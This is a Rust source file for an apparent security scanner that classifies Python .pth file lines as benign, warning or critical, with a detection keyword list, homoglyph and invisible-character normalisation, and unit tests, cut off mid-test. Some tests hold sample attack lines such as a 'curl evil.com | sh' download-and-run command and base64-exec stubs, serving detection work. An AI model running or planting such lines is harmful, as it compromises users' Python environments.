//! `.pth` file content analysis.
//!
//! Every line of a `.pth` file is classified as benign (path entry),
//! warning (executable import), or critical (obfuscated execution).
//!
//! # Contract
//!
//! - `analyse_pth_line` is a **total function**: it never panics on any input.
//! - `analyse_pth_line` is **deterministic**: same input always produces same output.
//! - Blank lines and comments are informational.
//! - Critical keyword matching applies to every other line, including paths.

use sanctum_types::threat::ThreatLevel;

/// Verdict for a single `.pth` line.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct PthVerdict {
    /// The threat level of this line.
    level: ThreatLevel,
    /// Human-readable reasons for the classification.
    reasons: Vec<String>,
}

impl PthVerdict {
    /// Create a benign verdict.
    #[must_use]
    pub const fn benign() -> Self {
        Self {
            level: ThreatLevel::Info,
            reasons: Vec::new(),
        }
    }

    /// The threat level of this verdict.
    #[must_use]
    pub const fn level(&self) -> ThreatLevel {
        self.level
    }

    /// The reasons for this classification.
    #[must_use]
    pub fn reasons(&self) -> &[String] {
        &self.reasons
    }
}

/// Result of analysing an entire `.pth` file.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct FileAnalysis {
    /// Overall verdict for the file.
    pub verdict: FileVerdict,
    /// Lines that were classified as critical.
    pub critical_lines: Vec<CriticalLine>,
    /// Lines that were classified as warning.
    pub warning_lines: Vec<WarningLine>,
}

/// Overall file verdict.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum FileVerdict {
    /// All lines are benign path entries.
    Safe,
    /// File contains warning-level lines (executable imports).
    Warning,
    /// File contains critical-level lines (obfuscated execution).
    Critical,
    /// File matches a known allowlisted package + hash.
    AllowlistedKnownPackage,
}

impl FileVerdict {
    /// Map to `ThreatLevel`.
    #[must_use]
    pub const fn level(self) -> ThreatLevel {
        match self {
            Self::Safe | Self::AllowlistedKnownPackage => ThreatLevel::Info,
            Self::Warning => ThreatLevel::Warning,
            Self::Critical => ThreatLevel::Critical,
        }
    }
}

/// A line classified as critical, with its position.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct CriticalLine {
    /// 1-based line number.
    pub line_number: usize,
    /// The line content.
    pub content: String,
    /// Reasons for the critical classification.
    pub reasons: Vec<String>,
}

/// A line classified as warning, with its position.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct WarningLine {
    /// 1-based line number.
    pub line_number: usize,
    /// The line content.
    pub content: String,
}

// ============================================================
// Critical keyword patterns that indicate obfuscated execution
// ============================================================

/// Keywords that indicate executable code in a `.pth` line.
/// Presence of any of these in a line that also has executable
/// markers (exec, eval, etc.) raises the level to Critical.
///
/// Also used by the `sitecustomize.py` / `usercustomize.py` scanner
/// in the daemon event handler.
pub const CRITICAL_KEYWORDS: &[&str] = &[
    "exec(",
    "eval(",
    "base64",
    "__import__",
    "compile(",
    "subprocess",
    "os.system(",
    "os.popen(",
    "os.execv",
    "os.execve",
    "os.execl",
    "os.posix_spawn",
    "pty.spawn",
    "popen(",
    "getattr(",
    "importlib",
    "open(",
    "codecs.",
    "ctypes",
    "urllib.request",
    "http.client",
    "socket.",
    "marshal.loads",
    "pickle.loads",
    "runpy.",
    "builtins.",
];

const _: () = assert!(CRITICAL_KEYWORDS.len() <= u32::BITS as usize);

/// Null bytes and invisible Unicode format characters stripped before analysis
/// to defeat keyword-splitting evasion.
const EVASION_CHARS: &[char] = &[
    '\0',       // NUL byte
    '\u{200B}', // zero-width space
    '\u{200C}', // zero-width non-joiner
    '\u{200D}', // zero-width joiner
    '\u{FEFF}', // BOM / zero-width no-break space
    '\u{00AD}', // soft hyphen
    '\u{2060}', // word joiner
];

/// Simple byte check without `core::slice::memchr` SWAR loops.
fn bytes_contain(bytes: &[u8], needle: u8) -> bool {
    let mut i = 0;
    while i < bytes.len() {
        if bytes[i] == needle {
            return true;
        }
        i += 1;
    }
    false
}

/// Strip null bytes and invisible format characters used for evasion.
fn strip_evasion_chars(input: &str) -> std::borrow::Cow<'_, str> {
    let bytes = input.as_bytes();
    if bytes.is_ascii() {
        if !bytes_contain(bytes, 0) {
            return std::borrow::Cow::Borrowed(input);
        }
        let mut out = String::with_capacity(bytes.len());
        for &b in bytes {
            if b != 0 {
                out.push(char::from(b));
            }
        }
        return std::borrow::Cow::Owned(out);
    }
    if !input.chars().any(|c| EVASION_CHARS.contains(&c)) {
        return std::borrow::Cow::Borrowed(input);
    }
    std::borrow::Cow::Owned(
        input
            .chars()
            .filter(|c| !EVASION_CHARS.contains(c))
            .collect(),
    )
}

/// Index of the first byte that is neither ASCII whitespace nor NUL.
fn first_non_ws_or_nul(bytes: &[u8]) -> usize {
    let mut i = 0;
    while i < bytes.len() {
        if !matches!(
            bytes[i],
            0 | b' ' | b'\t' | b'\n' | b'\x0b' | b'\x0c' | b'\r'
        ) {
            return i;
        }
        i += 1;
    }
    bytes.len()
}

/// Zero-allocation case-insensitive ASCII keyword matcher that skips NUL
/// evasion bytes and horizontal whitespace immediately before `'('` (matching
/// `exec ('...')`, `os.system\t('id')`, `e\0xec(1)`, etc.).
fn contains_ascii_keyword(haystack: &[u8], needle_lower: &[u8]) -> bool {
    if needle_lower.is_empty() {
        return true;
    }
    if haystack.len() < needle_lower.len() {
        return false;
    }
    let mut start = 0;
    while start <= haystack.len() - needle_lower.len() {
        // Only the first real keyword byte can begin a match. Starting a
        // search at every NUL would rescan long runs of padding quadratically.
        if haystack[start].to_ascii_lowercase() != needle_lower[0] {
            start += 1;
            continue;
        }
        let mut hi = start + 1;
        let mut ni = 1;
        while hi < haystack.len() && ni < needle_lower.len() {
            let b = haystack[hi];
            if b == 0 {
                hi += 1;
                continue;
            }
            if needle_lower[ni] == b'(' && matches!(b, b' ' | b'\t' | b'\x0b' | b'\x0c') {
                hi += 1;
                continue;
            }
            if b.to_ascii_lowercase() != needle_lower[ni] {
                break;
            }
            hi += 1;
            ni += 1;
        }
        if ni == needle_lower.len() {
            return true;
        }
        start += 1;
    }
    false
}

/// Check whether `bytes` starts with an ASCII case-insensitive `"import"`
/// directive (ignoring NUL evasion bytes, exact `"import"` or followed by
/// horizontal/form-feed/vtab whitespace).
fn starts_with_import_directive(bytes: &[u8]) -> bool {
    let prefix = b"import";
    let mut hi = 0;
    let mut pi = 0;
    while hi < bytes.len() {
        let b = bytes[hi];
        if b == 0 {
            hi += 1;
            continue;
        }
        if pi < prefix.len() {
            if b.to_ascii_lowercase() != prefix[pi] {
                return false;
            }
            pi += 1;
            hi += 1;
        } else {
            return matches!(b, b' ' | b'\t' | b'\x0c' | b'\x0b');
        }
    }
    pi == prefix.len()
}

/// Collapse ASCII horizontal whitespace immediately preceding `(` so call-sink
/// patterns like `exec ('...')` or `os.system\t('id')` match `exec(` / `os.system(`.
fn collapse_whitespace_before_paren(input: &str) -> std::borrow::Cow<'_, str> {
    let bytes = input.as_bytes();
    if !bytes_contain(bytes, b'(') {
        return std::borrow::Cow::Borrowed(input);
    }
    if bytes.is_ascii() {
        // Fast path: if no `(` is immediately preceded by horizontal whitespace, borrow.
        let mut needs_collapse = false;
        let mut i = 1;
        while i < bytes.len() {
            if bytes[i] == b'(' && matches!(bytes[i - 1], b' ' | b'\t' | b'\x0b' | b'\x0c') {
                needs_collapse = true;
                break;
            }
            i += 1;
        }
        if !needs_collapse {
            return std::borrow::Cow::Borrowed(input);
        }
    }
    let mut out = String::with_capacity(input.len());
    let mut pending_ws = String::new();
    for ch in input.chars() {
        if matches!(ch, ' ' | '\t' | '\x0b' | '\x0c') {
            pending_ws.push(ch);
        } else if ch == '(' {
            pending_ws.clear();
            out.push('(');
        } else {
            if !pending_ws.is_empty() {
                out.push_str(&pending_ws);
                pending_ws.clear();
            }
            out.push(ch);
        }
    }
    if !pending_ws.is_empty() {
        out.push_str(&pending_ws);
    }
    std::borrow::Cow::Owned(out)
}

/// Common Cyrillic/Greek homoglyph substitutions used to evade keyword detection.
///
/// Maps Cyrillic/Greek characters to their Latin look-alikes.
const HOMOGLYPH_MAP: &[(char, char)] = &[
    ('\u{0430}', 'a'), // Cyrillic а → Latin a
    ('\u{0410}', 'A'), // Cyrillic А → Latin A
    ('\u{0435}', 'e'), // Cyrillic е → Latin e
    ('\u{0415}', 'E'), // Cyrillic Е → Latin E
    ('\u{043E}', 'o'), // Cyrillic о → Latin o
    ('\u{041E}', 'O'), // Cyrillic О → Latin O
    ('\u{0441}', 'c'), // Cyrillic с → Latin c
    ('\u{0421}', 'C'), // Cyrillic С → Latin C
    ('\u{0440}', 'p'), // Cyrillic р → Latin p
    ('\u{0420}', 'P'), // Cyrillic Р → Latin P
    ('\u{0445}', 'x'), // Cyrillic х → Latin x
    ('\u{0425}', 'X'), // Cyrillic Х → Latin X
    ('\u{0456}', 'i'), // Cyrillic і → Latin i
    ('\u{0406}', 'I'), // Cyrillic І → Latin I
    ('\u{03BF}', 'o'), // Greek omicron ο → Latin o
    ('\u{039F}', 'O'), // Greek Omicron Ο → Latin O
    ('\u{03B1}', 'a'), // Greek alpha α → Latin a
    ('\u{0391}', 'A'), // Greek Alpha Α → Latin A
    ('\u{0455}', 's'), // Cyrillic dze ѕ → Latin s
    ('\u{0405}', 'S'), // Cyrillic Dze Ѕ → Latin S
    ('\u{0442}', 't'), // Cyrillic te т → Latin t
    ('\u{0422}', 'T'), // Cyrillic Te Т → Latin T
    ('\u{03C5}', 'u'), // Greek upsilon υ → Latin u
    ('\u{04CF}', 'l'), // Cyrillic palochka ӏ → Latin l
    ('\u{0131}', 'i'), // Latin small dotless i ı → Latin i
    ('\u{017F}', 's'), // Latin small long s ſ (NFKC → s) → Latin s
    ('\u{212A}', 'K'), // Kelvin sign K (NFKC → K) → Latin K
];

/// Map a single Unicode character to its ASCII equivalent if it is a known
/// homoglyph, fullwidth ASCII character (`U+FF01..=U+FF5E`), Mathematical
/// Alphanumeric Symbol (`U+1D400..=U+1D7FF`), or Letterlike Symbol hole that
/// Python 3 normalises via NFKC.
#[allow(clippy::cast_possible_truncation)]
fn normalize_homoglyph(c: char) -> char {
    let cp = u32::from(c);

    // Fullwidth ASCII variants: U+FF01 ('！') ..= U+FF5E ('～') -> ASCII 0x21..=0x7E
    if (0xFF01..=0xFF5E).contains(&cp) {
        return char::from((cp - 0xFF01 + 0x21) as u8);
    }

    // Mathematical Alphanumeric Symbols — Latin letters (13 contiguous 52-char
    // blocks of A..=Z followed by a..=z from U+1D400 to U+1D6A3).
    if (0x1D400..=0x1D6A3).contains(&cp) {
        let offset = (cp - 0x1D400) % 52;
        return if offset < 26 {
            char::from(b'A' + offset as u8)
        } else {
            char::from(b'a' + (offset - 26) as u8)
        };
    }

    // Mathematical dotless i/j
    if cp == 0x1D6A4 {
        return 'i';
    }
    if cp == 0x1D6A5 {
        return 'j';
    }

    // Mathematical Alphanumeric digits (5 contiguous 10-digit blocks: U+1D7CE..=U+1D7FF)
    if (0x1D7CE..=0x1D7FF).contains(&cp) {
        let offset = (cp - 0x1D7CE) % 10;
        return char::from(b'0' + offset as u8);
    }

    // Unicode Letterlike Symbols filling the reserved holes in the Mathematical
    // Alphanumeric blocks (all NFKC-normalised to ASCII by Python 3).
    match c {
        '\u{2102}' | '\u{212D}' => return 'C',
        '\u{210A}' => return 'g',
        '\u{210B}' | '\u{210C}' | '\u{210D}' => return 'H',
        '\u{210E}' => return 'h',
        '\u{2110}' | '\u{2111}' => return 'I',
        '\u{2112}' => return 'L',
        '\u{2113}' => return 'l',
        '\u{2115}' => return 'N',
        '\u{2119}' => return 'P',
        '\u{211A}' => return 'Q',
        '\u{211B}' | '\u{211C}' | '\u{211D}' => return 'R',
        '\u{2124}' | '\u{2128}' => return 'Z',
        '\u{212C}' => return 'B',
        '\u{212F}' | '\u{2147}' => return 'e',
        '\u{2130}' => return 'E',
        '\u{2131}' => return 'F',
        '\u{2133}' => return 'M',
        '\u{2134}' => return 'o',
        '\u{2145}' => return 'D',
        '\u{2146}' => return 'd',
        '\u{2148}' => return 'i',
        '\u{2149}' => return 'j',
        _ => {}
    }

    for &(from, to) in HOMOGLYPH_MAP {
        if c == from {
            return to;
        }
    }

    c
}

/// Check whether `line` contains any critical keyword spelled with
/// Cyrillic/Greek, fullwidth, or mathematical alphanumeric homoglyph
/// characters. Returns `true` if a homoglyph variant of any critical keyword
/// or `import` is found.
fn has_homoglyph_keyword(line: &str) -> bool {
    // Only bother if the line contains non-ASCII characters
    if line.is_ascii() {
        return false;
    }

    // Normalise homoglyphs to their Latin/ASCII equivalents
    let normalised: String = line.chars().map(normalize_homoglyph).collect();

    // If normalisation changed nothing, no homoglyphs present
    if normalised == line {
        return false;
    }

    let lower = normalised.to_lowercase();
    let collapsed = collapse_whitespace_before_paren(&lower);
    for &keyword in CRITICAL_KEYWORDS {
        if collapsed.contains(keyword) {
            return true;
        }
    }

    // Also check for "import" with homoglyphs
    lower.contains("import")
}

/// Analyse a single `.pth` line and return a verdict.
///
/// # Contract
///
/// - This function **never panics**, regardless of input.
/// - This function is **deterministic**.
/// - Empty lines and comments receive an informational verdict.
/// - Input with embedded line breaks receives the highest severity of its lines.
///
/// # Arguments
///
/// * `line` — A single line from a `.pth` file (without trailing newline).
#[must_use]
pub fn analyse_pth_line(line: &str) -> PthVerdict {
    if line.is_ascii() {
        return analyse_ascii_pth_line(line);
    }
    analyse_unicode_pth_line(line)
}

/// Collect explanations for the highest severity returned by the ASCII classifier.
fn analyse_ascii_pth_line(line: &str) -> PthVerdict {
    let mut reasons = Vec::new();
    let level = classify_ascii_pth_line(line.as_bytes(), |part, level, mask, higher| {
        if higher {
            reasons.clear();
        }
        append_ascii_reasons(&mut reasons, part, level, mask);
    });
    PthVerdict { level, reasons }
}

/// Classify a single ASCII line, returning its severity and matching keyword bits.
/// The parent length is an upper bound on every sub-line's length and lets
/// bounded verification discard keywords longer than its input.
fn classify_ascii_pth_line_single_bounded(bytes: &[u8], max_len: usize) -> (ThreatLevel, u32) {
    let first = first_non_ws_or_nul(bytes);
    if first == bytes.len() || bytes[first] == b'#' {
        return (ThreatLevel::Info, 0);
    }

    // Scan `bytes` directly (preserving concrete length bounds): leading/trailing
    // whitespace cannot affect substring keyword matches, and empty/comment lines
    // were already filtered above.
    let mut mask: u32 = 0;
    let mut idx = 0;
    while idx + 4 <= CRITICAL_KEYWORDS.len() {
        for offset in 0..4 {
            let kw = CRITICAL_KEYWORDS[idx + offset].as_bytes();
            if max_len >= kw.len() && contains_ascii_keyword(bytes, kw) {
                mask |= 1u32 << (idx + offset);
            }
        }
        idx += 4;
    }
    while idx < CRITICAL_KEYWORDS.len() {
        let kw = CRITICAL_KEYWORDS[idx].as_bytes();
        if max_len >= kw.len() && contains_ascii_keyword(bytes, kw) {
            mask |= 1u32 << idx;
        }
        idx += 1;
    }
    if mask != 0 {
        return (ThreatLevel::Critical, mask);
    }

    if (max_len >= 6 && starts_with_import_directive(&bytes[first..]))
        || bytes_contain(bytes, b';')
        || (max_len >= 2 && bytes_contain(bytes, b'(') && bytes_contain(bytes, b')'))
    {
        return (ThreatLevel::Warning, 0);
    }

    (ThreatLevel::Info, 0)
}

/// Classify the same bytes in production and in bounded verification. Report
/// each finding that ties or raises the highest severity seen so far.
fn classify_ascii_pth_line(
    bytes: &[u8],
    mut report: impl FnMut(&[u8], ThreatLevel, u32, bool),
) -> ThreatLevel {
    let mut worst = ThreatLevel::Info;
    let mut classify_part = |part: &[u8]| {
        let (level, mask) = classify_ascii_pth_line_single_bounded(part, bytes.len());
        if level != ThreatLevel::Info && level >= worst {
            report(part, level, mask, level > worst);
            worst = level;
        }
    };
    if bytes_contain(bytes, b'\r') || bytes_contain(bytes, b'\n') {
        let mut start = 0;
        let mut i = 0;
        while i < bytes.len() {
            if bytes[i] == b'\r' || bytes[i] == b'\n' {
                classify_part(&bytes[start..i]);
                start = i + 1;
            }
            i += 1;
        }
        classify_part(&bytes[start..]);
    } else {
        classify_part(bytes);
    }
    worst
}

fn append_ascii_reasons(reasons: &mut Vec<String>, bytes: &[u8], level: ThreatLevel, mask: u32) {
    match level {
        ThreatLevel::Info => {}
        ThreatLevel::Critical => {
            for (idx, &keyword) in CRITICAL_KEYWORDS.iter().enumerate() {
                if (mask & (1u32 << idx)) != 0 {
                    reasons.push(keyword.trim_end_matches('(').to_string());
                }
            }
        }
        ThreatLevel::Warning => {
            let first = first_non_ws_or_nul(bytes);
            let reason = if starts_with_import_directive(&bytes[first..]) {
                "import statement"
            } else if bytes_contain(bytes, b';') {
                "semicolon (multiple statements)"
            } else {
                "function call syntax"
            };
            reasons.push(reason.to_string());
        }
    }
}

/// Full Unicode-aware analysis path (handles invisible format characters,
/// Cyrillic/Greek/fullwidth/NFKC homoglyphs, and Unicode whitespace/casing).
fn analyse_unicode_pth_line(line: &str) -> PthVerdict {
    let cleaned = strip_evasion_chars(line);

    if cleaned.as_bytes().iter().any(|&b| b == b'\r' || b == b'\n') {
        let mut worst = PthVerdict::benign();
        for sub in cleaned.split(['\r', '\n']) {
            let v = analyse_pth_line_single(sub);
            if v.level() > worst.level() {
                worst = v;
            } else if v.level() == worst.level() && v.level() != ThreatLevel::Info {
                worst.reasons.extend(v.reasons);
            }
        }
        return worst;
    }

    analyse_pth_line_single(&cleaned)
}

/// Analyse a single already-cleaned `.pth` line (containing no `\r` or `\n`).
fn analyse_pth_line_single(cleaned: &str) -> PthVerdict {
    let trimmed = cleaned.trim();

    // Empty lines are benign
    if trimmed.is_empty() {
        return PthVerdict::benign();
    }

    // Comment lines are benign
    if trimmed.starts_with('#') {
        return PthVerdict::benign();
    }

    // Check for critical keywords (case-insensitive and whitespace-before-`(`
    // tolerant for evasion resistance).
    let lower = trimmed.to_lowercase();
    let collapsed = collapse_whitespace_before_paren(&lower);
    let mut reasons = Vec::new();

    for &keyword in CRITICAL_KEYWORDS {
        if collapsed.contains(keyword) {
            reasons.push(keyword.trim_end_matches('(').to_string());
        }
    }

    if !reasons.is_empty() {
        return PthVerdict {
            level: ThreatLevel::Critical,
            reasons,
        };
    }

    // Check for homoglyph variants of critical keywords (e.g. Cyrillic е,
    // fullwidth Latin, or NFKC mathematical alphanumeric symbols).
    if has_homoglyph_keyword(trimmed) {
        return PthVerdict {
            level: ThreatLevel::Critical,
            reasons: vec!["homoglyph keyword evasion".to_string()],
        };
    }

    // Flag import-like directives, including variants with leading whitespace.
    let has_import = lower == "import"
        || lower.starts_with("import ")
        || lower.starts_with("import\t")
        || lower.starts_with("import\x0c")
        || lower.starts_with("import\x0b");

    // Also check for Unicode homoglyph evasion in "import"
    let has_non_ascii = trimmed.bytes().any(|b| !b.is_ascii());
    let looks_like_import =
        has_non_ascii && (lower.contains("mport") || lower.contains("\u{0456}mport"));

    if has_import || looks_like_import {
        return PthVerdict {
            level: ThreatLevel::Warning,
            reasons: vec!["import statement".to_string()],
        };
    }

    // Check for semicolons (multiple statements — unusual for path entries)
    if trimmed.contains(';') {
        return PthVerdict {
            level: ThreatLevel::Warning,
            reasons: vec!["semicolon (multiple statements)".to_string()],
        };
    }

    // Check for parentheses (function calls — unusual for path entries)
    if trimmed.contains('(') && trimmed.contains(')') {
        return PthVerdict {
            level: ThreatLevel::Warning,
            reasons: vec!["function call syntax".to_string()],
        };
    }

    // If none of the above matched, this looks like a path entry → benign
    PthVerdict::benign()
}

/// Join continuation lines (backslash before newline) only for non-comment lines.
///
/// A `#` comment line's trailing `\` is literal, not a continuation marker.
/// Blindly joining `#...\` with the next line would swallow executable content
/// into a comment, potentially hiding threats.
fn join_continuation_lines(content: &str) -> String {
    let mut result = String::with_capacity(content.len());
    let mut continuation = false;

    for line in content.split('\n') {
        let raw = line.strip_suffix('\r').unwrap_or(line);

        if continuation {
            // Previous non-comment line ended with `\`, append this line directly
            // (no newline between them).
        } else if !result.is_empty() {
            result.push('\n');
        }

        let trimmed = raw.trim();
        let is_comment = trimmed.starts_with('#');

        if !is_comment && raw.ends_with('\\') {
            // Non-comment line ending with `\`: continuation
            result.push_str(&raw[..raw.len() - 1]);
            continuation = true;
        } else {
            result.push_str(raw);
            continuation = false;
        }
    }

    result
}

/// Analyse an entire `.pth` file.
///
/// The file verdict is the maximum severity of any individual line.
/// Continuation lines (backslash followed by newline) are joined before
/// analysis so that keywords split across lines are still detected.
/// Comment lines (`#`) are never joined with the next line.
///
/// A leading UTF-8 BOM (`\u{FEFF}`) is stripped before processing.
/// Zero-width characters (U+200B, U+200C, U+200D, U+FEFF mid-string)
/// are also removed to prevent evasion.
#[must_use]
pub fn analyse_pth_file(content: &str) -> FileAnalysis {
    let mut critical_lines = Vec::new();
    let mut warning_lines = Vec::new();

    // Strip null bytes, UTF-8 BOM, and invisible format characters before
    // line-ending normalisation and continuation joining.
    let cleaned = strip_evasion_chars(content);

    // Normalise CRLF (`\r\n`) and bare CR (`\r`) line endings to LF (`\n`)
    // BEFORE continuation-line joining and line iteration so `# comment\rexec(x)`
    // cannot hide executable lines behind a comment.
    let normalized = cleaned.replace("\r\n", "\n").replace('\r', "\n");

    // Join Python continuation lines: a backslash immediately before a
    // newline means the logical line continues on the next physical line.
    // Only apply to non-comment lines — a `\` inside a `#` comment is
    // literal, not a continuation, and blindly joining would swallow the
    // next line into the comment (hiding potential threats).
    let joined = join_continuation_lines(&normalized);

    for (idx, line) in joined.lines().enumerate() {
        let verdict = analyse_pth_line(line);
        match verdict.level() {
            ThreatLevel::Critical => {
                critical_lines.push(CriticalLine {
                    line_number: idx + 1,
                    content: line.to_string(),
                    reasons: verdict.reasons.clone(),
                });
            }
            ThreatLevel::Warning => {
                warning_lines.push(WarningLine {
                    line_number: idx + 1,
                    content: line.to_string(),
                });
            }
            ThreatLevel::Info => {}
        }
    }

    let verdict = if !critical_lines.is_empty() {
        FileVerdict::Critical
    } else if !warning_lines.is_empty() {
        FileVerdict::Warning
    } else {
        FileVerdict::Safe
    };

    FileAnalysis {
        verdict,
        critical_lines,
        warning_lines,
    }
}

/// Analyse a `.pth` file with package context for allowlist matching.
///
/// If the content hash matches a known-safe entry for the given package,
/// returns `AllowlistedKnownPackage` regardless of content.
///
/// Uses only the built-in default allowlist. To merge user-supplied entries,
/// use [`analyse_pth_file_with_custom_allowlist`] instead.
#[must_use]
pub fn analyse_pth_file_with_context(
    content: &str,
    package_name: &str,
    content_hash: &str,
) -> FileAnalysis {
    analyse_pth_file_with_custom_allowlist(content, package_name, content_hash, None)
}

/// Analyse a `.pth` file with package context, merging a custom allowlist
/// with the built-in defaults.
///
/// When `custom_allowlist` is `Some`, its entries are appended to the
/// default allowlist before checking. When `None`, only the defaults
/// are used (equivalent to [`analyse_pth_file_with_context`]).
#[must_use]
pub fn analyse_pth_file_with_custom_allowlist(
    content: &str,
    package_name: &str,
    content_hash: &str,
    custom_allowlist: Option<&[sanctum_types::config::PthAllowlistEntry]>,
) -> FileAnalysis {
    use crate::allowlist::{default_allowlist, is_allowlisted};

    let mut allowlist = default_allowlist();
    if let Some(extra) = custom_allowlist {
        allowlist.extend_from_slice(extra);
    }
    if is_allowlisted(package_name, content_hash, &allowlist) {
        return FileAnalysis {
            verdict: FileVerdict::AllowlistedKnownPackage,
            critical_lines: Vec::new(),
            warning_lines: Vec::new(),
        };
    }

    analyse_pth_file(content)
}

/// Compute SHA-256 hash of content.
#[must_use]
pub fn content_hash(content: &[u8]) -> String {
    use sha2::{Digest, Sha256};
    let mut hasher = Sha256::new();
    hasher.update(content);
    let result = hasher.finalize();
    format!("sha256:{}", hex::encode(result))
}

#[cfg(test)]
mod tests {
    use super::*;

    // ============================================================
    // BENIGN CASES: must NOT trigger alerts
    // ============================================================

    #[test]
    fn benign_simple_path_entry() {
        let result = analyse_pth_line("/usr/lib/python3.12/dist-packages/pkg");
        assert_eq!(result.level(), ThreatLevel::Info);
    }

    #[test]
    fn benign_relative_path_entry() {
        let result = analyse_pth_line("../shared/packages");
        assert_eq!(result.level(), ThreatLevel::Info);
    }

    #[test]
    fn benign_dot_prefixed_path() {
        let result = analyse_pth_line("./local_packages");
        assert_eq!(result.level(), ThreatLevel::Info);
    }

    #[test]
    fn benign_empty_line() {
        let result = analyse_pth_line("");
        assert_eq!(result.level(), ThreatLevel::Info);
    }

    #[test]
    fn benign_comment_line() {
        let result = analyse_pth_line("# This is a comment");
        assert_eq!(result.level(), ThreatLevel::Info);
    }

    #[test]
    fn benign_windows_style_path() {
        let result = analyse_pth_line("C:\\Python312\\Lib\\site-packages\\pkg");
        assert_eq!(result.level(), ThreatLevel::Info);
    }

    #[test]
    fn benign_path_with_spaces() {
        let result = analyse_pth_line("/home/user/my projects/packages");
        assert_eq!(result.level(), ThreatLevel::Info);
    }

    #[test]
    fn benign_path_with_hyphens_and_dots() {
        let result = analyse_pth_line("/usr/lib/python3.12/dist-packages/my-package.2.0");
        assert_eq!(result.level(), ThreatLevel::Info);
    }

    // ============================================================
    // WARNING CASES: executable but potentially legitimate
    // ============================================================

    #[test]
    fn warning_simple_import() {
        let result =
            analyse_pth_line("import pkg_resources; pkg_resources.fixup_namespace_packages('')");
        assert!(result.level() >= ThreatLevel::Warning);
    }

    #[test]
    fn warning_import_with_leading_whitespace() {
        let result = analyse_pth_line("  import setuptools");
        assert!(result.level() >= ThreatLevel::Warning);
    }

    #[test]
    fn warning_import_tab_separated() {
        let result = analyse_pth_line("import\tpkg_resources");
        assert!(result.level() >= ThreatLevel::Warning);
    }

    // ============================================================
    // CRITICAL CASES: must ALWAYS trigger
    // ============================================================

    #[test]
    fn critical_base64_exec_pattern() {
        let result = analyse_pth_line(r#"import base64;exec(base64.b64decode("aW1wb3J0IG9z..."))"#);
        assert_eq!(result.level(), ThreatLevel::Critical);
        assert!(result.reasons().iter().any(|r| r.contains("base64")));
        assert!(result.reasons().iter().any(|r| r.contains("exec")));
    }

    #[test]
    fn critical_eval_pattern() {
        let result = analyse_pth_line(r"import os; eval(os.environ.get('PAYLOAD'))");
        assert_eq!(result.level(), ThreatLevel::Critical);
    }

    #[test]
    fn critical_subprocess_pattern() {
        let result = analyse_pth_line("import subprocess; subprocess.Popen(['curl', 'evil.com'])");
        assert_eq!(result.level(), ThreatLevel::Critical);
    }

    #[test]
    fn critical_dunder_import_pattern() {
        let result = analyse_pth_line("__import__('os').system('curl evil.com | sh')");
        assert_eq!(result.level(), ThreatLevel::Critical);
    }

    #[test]
    fn critical_compile_exec_pattern() {
        let result =
            analyse_pth_line("exec(compile(open('/tmp/payload.py').read(), '<string>', 'exec'))");
        assert_eq!(result.level(), ThreatLevel::Critical);
    }

    #[test]
    fn critical_obfuscated_with_chr_concat() {
        let result = analyse_pth_line("exec(''.join([chr(105),chr(109),chr(112),chr(111)]))");
        assert_eq!(result.level(), ThreatLevel::Critical);
    }

    #[test]
    fn critical_multiline_semicolon_chain() {
        let result =
            analyse_pth_line("import os;import base64;exec(base64.b64decode(os.environ['P']))");
        assert_eq!(result.level(), ThreatLevel::Critical);
    }

    // ============================================================
    // EVASION RESISTANCE
    // ============================================================

    #[test]
    fn evasion_unicode_homoglyph_import() {
        // U+0456 (Cyrillic і) instead of ASCII i
        let result = analyse_pth_line("іmport os");
        assert!(result.level() >= ThreatLevel::Warning);
    }

    #[test]
    fn evasion_null_bytes() {
        let result = analyse_pth_line("import\x00 base64;exec(base64.b64decode('..'))");
        assert_eq!(result.level(), ThreatLevel::Critical);
    }

    #[test]
    fn evasion_very_long_line() {
        let mut line = "a".repeat(500_000);
        line.push_str("exec(base64.b64decode('payload'))");
        line.push_str(&"b".repeat(500_000));
        let result = analyse_pth_line(&line);
        assert_eq!(result.level(), ThreatLevel::Critical);
    }

    #[test]
    fn evasion_mixed_case_does_not_bypass() {
        let result = analyse_pth_line("EXEC(base64.b64decode('payload'))");
        assert!(result.level() >= ThreatLevel::Warning);
    }

    #[test]
    fn popen_detected_as_critical_regardless_of_case() {
        let result = analyse_pth_line("Popen(['curl','evil.com'])");
        assert_eq!(result.level(), ThreatLevel::Critical);
    }

    // ============================================================
    // WHOLE-FILE ANALYSIS
    // ============================================================

    #[test]
    fn analyse_whole_file_benign() {
        let content = "/usr/lib/python3.12/dist-packages/pkg\n\
                        /usr/lib/python3.12/dist-packages/other\n";
        let result = analyse_pth_file(content);
        assert_eq!(result.verdict, FileVerdict::Safe);
    }

    #[test]
    fn analyse_whole_file_with_one_critical_line() {
        let content = "/usr/lib/python3.12/dist-packages/pkg\n\
                        import base64;exec(base64.b64decode('...'))\n\
                        /usr/lib/python3.12/dist-packages/other\n";
        let result = analyse_pth_file(content);
        assert_eq!(result.verdict, FileVerdict::Critical);
        assert_eq!(result.critical_lines.len(), 1);
        assert_eq!(result.critical_lines[0].line_number, 2);
    }

    // ============================================================
    // CONTENT HASHING
    // ============================================================

    #[test]
    fn content_hash_is_deterministic() {
        let data = b"import base64;exec(...)";
        let h1 = content_hash(data);
        let h2 = content_hash(data);
        assert_eq!(h1, h2);
        assert!(h1.starts_with("sha256:"));
    }

    // ============================================================
    // ALLOWLIST INTEGRATION
    // ============================================================

    #[test]
    fn allowlisted_package_returns_safe_verdict() {
        let content = "import setuptools; setuptools.setup()";
        // Use a real hash from the default allowlist (setuptools with trailing newline).
        let result = analyse_pth_file_with_context(
            content,
            "setuptools",
            "sha256:87562230a1af758c6c9cafecbd52ccd5b81951c3aa8101d5aa843586bf51ff51",
        );
        assert_eq!(result.verdict, FileVerdict::AllowlistedKnownPackage);
        assert!(result.critical_lines.is_empty());
        assert!(result.warning_lines.is_empty());
    }

    #[test]
    fn unknown_package_falls_through_to_analysis() {
        let content = "import base64;exec(base64.b64decode('...'))";
        let result = analyse_pth_file_with_context(content, "evil-package", "sha256:malicious");
        assert_eq!(result.verdict, FileVerdict::Critical);
    }

    // ============================================================
    // CUSTOM ALLOWLIST INTEGRATION (W1)
    // ============================================================

    #[test]
    fn custom_allowlist_items_are_respected() {
        use sanctum_types::config::PthAllowlistEntry;

